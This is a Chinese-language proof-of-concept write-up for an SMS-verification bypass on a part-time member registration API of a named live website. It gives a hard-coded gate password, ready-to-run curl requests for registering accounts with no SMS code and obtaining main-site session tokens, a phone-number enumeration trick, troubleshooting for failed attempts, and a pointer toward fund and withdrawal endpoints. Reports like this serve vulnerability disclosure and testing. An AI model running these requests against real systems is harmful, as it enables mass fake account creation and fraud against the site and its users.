# 兼职会员注册绕过短信验证 → 取得主站普通用户会话

## 0. 成因
`/member_spec/parttime_join.html` 的「访问密码」只是前端 JS 常量：

```javascript
const GATE_PASSWORD = 'zhonghuicang888';
// 注册逻辑实际发出的请求体只有：
// { name, phone, password, confirm_password, promoter_code }
fetch(API + '/register', { method:'POST', body: JSON.stringify({ name, phone, password, confirm_password, promoter_code }) })
```

关键点：**请求体里没有 sms_code 字段**，服务端 `/api/parttime/register` 也没有任何访问门 / 短信 / 图形验证码校验。
该接口建出来的就是主站普通 H5 用户（`is_parttime=1`），同一套账号密码体系。

## 1. 前置条件
- 目标站点可达，<TARGET> = 站点根（本例 https://www.zhonghuicang.cn）
- 一个**尚未注册**的 11 位手机号（可用探测接口 `/api/user/change_pwd` 返回「用户不存在」的号码）
- 无需登录、无需短信、无需验证码、无需收码手机

## 2. 复现步骤

### 2.1 确认门是前端常量（可选，用于定性）
```bash
curl -s "<TARGET>/member_spec/parttime_join.html" | grep -iE "GATE_PASSWORD|/register"
```

### 2.2 直接注册（不带 sms_code）
```bash
curl -s -X POST "<TARGET>/api/parttime/register" \
  -H 'Content-Type: application/json' \
  -d '{"name":"测试账号","phone":"13800000000","password":"Test123456","confirm_password":"Test123456","promoter_code":""}'
```
命中回显：
```json
{"status":200,"message":"success","data":{"token":"eyJ...","parttime_code":"A0004","name":"测试账号"}}
```

### 2.3 用同一账号换主站用户 JWT
```bash
curl -s -X POST "<TARGET>/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"account":"13800000000","password":"Test123456"}'
```
命中回显（节选）：
```json
{"status":200,"message":"success","data":{"token":"eyJ...","exp":31536000,
 "user":{"uid":991087,"account":"13800000000","phone":"13800000000","now_money":"0.00","is_parttime":1,"promoter_code":"A0004","is_promoter":1}}}
```

### 2.4 证明会话真实有效
```bash
curl -s "<TARGET>/api/user" -H "X-Token: Bearer <2.3 的 token>"
```
回显 `{"status":200,"data":{"uid":991087,...,"now_money":"0.00","is_parttime":1,...}}`，uid 与登录返回一致。

**鉴权头易错点**：该站只认 `X-Token: Bearer <jwt>`；用 `Authorization: Bearer <jwt>` 会被当成未登录。

## 3. 判据
1. `/api/parttime/register` 在无 cookie、无短信码、无验证码的情况下返回 status:200 并给出 token/parttime_code → 注册旁路成立。
2. `/api/auth/login` 用该手机号+密码返回 status:200 且 user.uid 非空 → 兼职账号即主站普通用户。
3. `/api/user` 带 X-Token 能回读同一 uid 与 now_money → 会话可用，可继续打用户侧资金/提现接口。

## 4. 阴性对照（证明常规短信链路本身是强校验）
```bash
curl -s -X POST "<TARGET>/api/auth/register" -H 'Content-Type: application/json' \
  -d '{"phone":"13800000001","pwd":"Test123456","sms_code":"0000"}'
# → {"status":400,"message":"短信验证码不正确或已过期，请重新获取"}

curl -s -X POST "<TARGET>/api/auth/smslogin" -H 'Content-Type: application/json' -d '{"phone":"13800000001"}'
# → {"status":400,"message":"短信验证码不能为空"}
```
即主注册/短信登录都被短信码卡住，兼职注册是独立的免短信旁路。

## 5. 失败时的常见原因
- 手机号已存在：换一个 `/api/user/change_pwd` 判定为「用户不存在」的号。
- 字段名写错（如 pwd/confirm）：按 2.2 的 name/phone/password/confirm_password/promoter_code 原样传。
- token 头写错：必须 `X-Token: Bearer <jwt>`，不是 Authorization。
- 密码过短/过弱被服务端拒：用 ≥8 位混合口令（本例 Test123456）。

## 6. 影响与延伸
- 任何人可批量建合法普通用户账号，绕过全站强制的手机号+短信验证。
- 该会话可直接访问用户侧接口（自身资料/账本/提现相关），是后续资金类测试的入口；是否有余额可动取决于业务权限，本案注册新号 now_money=0.00。
